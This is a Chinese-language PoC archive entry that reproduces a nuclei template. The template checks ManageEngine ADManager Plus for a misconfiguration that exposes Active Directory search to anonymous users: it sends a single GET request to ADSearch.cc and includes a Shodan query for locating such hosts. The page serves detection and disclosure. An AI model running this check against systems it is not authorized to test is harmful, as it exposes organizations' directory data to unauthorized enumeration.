---
title: 'manage-engine-ad-search: Manage Engine AD Search'
cve: ''
severity: 高危
type: ''
vendor: zohocorp
product: Manage Engine AD Search
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/manage-engine-ad-search.yaml
biupoc_url: https://poc.biu.life/ti/bUHjm8YTezPyD-aoDuaELN6TYjSyD6RAFKJetY1wKsW45Ee-D690ENYMONaD0dk7hTDioj-bP63tBllfP0U
references:
- https://www.manageengine.com/products/ad-manager/active-directory-objects-search-tool.html
- https://www.manageengine.com/products/ad-manager/help/admin-settings/active-directory-ad-search-settings.html
- https://www.manageengine.com/products/ad-manager/active-directory-api/find-ad-user.html
- https://www.manageengine.com/products/ad-manager/active_directory_search-self-service.html
- https://www.manageengine.com/products/ad-manager/windows-ad-explorer-search-user.html
- https://www.manageengine.com/products/free-windows-active-directory-tools/free-windows-active-directory-query-tool.html
- https://www.manageengine.com/products/ad-manager/admanager-kb/search-active-directory-users.html
- https://www.manageengine.com/products/ad-manager/
- https://www.manageengine.com/products/ad-manager/active-directory-search-self-service.html
---

# manage-engine-ad-search: Manage Engine AD Search

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bUHjm8YTezPyD-aoDuaELN6TYjSyD6RAFKJetY1wKsW45Ee-D690ENYMONaD0dk7hTDioj-bP63tBllfP0U) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Manage Engine AD Search
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Manage Engine AD Manager service can be configured to allow anonymous users to browse the AD list remotely.

## PoC

```yaml
id: manage-engine-ad-search

info:
  name: Manage Engine AD Search
  author: PR3R00T
  severity: high
  description: Manage Engine AD Manager service can be configured to allow anonymous users to browse the AD list remotely.
  classification:
    cpe: cpe:2.3:a:zohocorp:manageengine_admanager_plus:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: zohocorp
    product: manageengine_admanager_plus
    shodan-query: title:"ManageEngine"
  tags: unauth,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/ADSearch.cc?methodToCall=search"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "ManageEngine"
          - "Showing Objects Of"
          - "Export as"
        condition: and

      - type: word
        part: body
        words:
          - "This search has been disabled"
        negative: true

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100f4bac2f97a1e48cd1ef71c34e2b0804123bf7dbbc5a76a7bdea497498dd2f5c102201d22d1e591f516e842c170bfecc7ee7b59fa52cf51babbf01a0d848a08cf663c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_manage-engine-ad-search-manage-engine-ad-search.yaml`](../../pocs/2025/2025_manage-engine-ad-search-manage-engine-ad-search.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/manage-engine-ad-search.yaml
- https://www.manageengine.com/products/ad-manager/active-directory-objects-search-tool.html
- https://www.manageengine.com/products/ad-manager/help/admin-settings/active-directory-ad-search-settings.html
- https://www.manageengine.com/products/ad-manager/active-directory-api/find-ad-user.html
- https://www.manageengine.com/products/ad-manager/active_directory_search-self-service.html
- https://www.manageengine.com/products/ad-manager/windows-ad-explorer-search-user.html
- https://www.manageengine.com/products/free-windows-active-directory-tools/free-windows-active-directory-query-tool.html
- https://www.manageengine.com/products/ad-manager/admanager-kb/search-active-directory-users.html
- https://www.manageengine.com/products/ad-manager/
- https://www.manageengine.com/products/ad-manager/active-directory-search-self-service.html
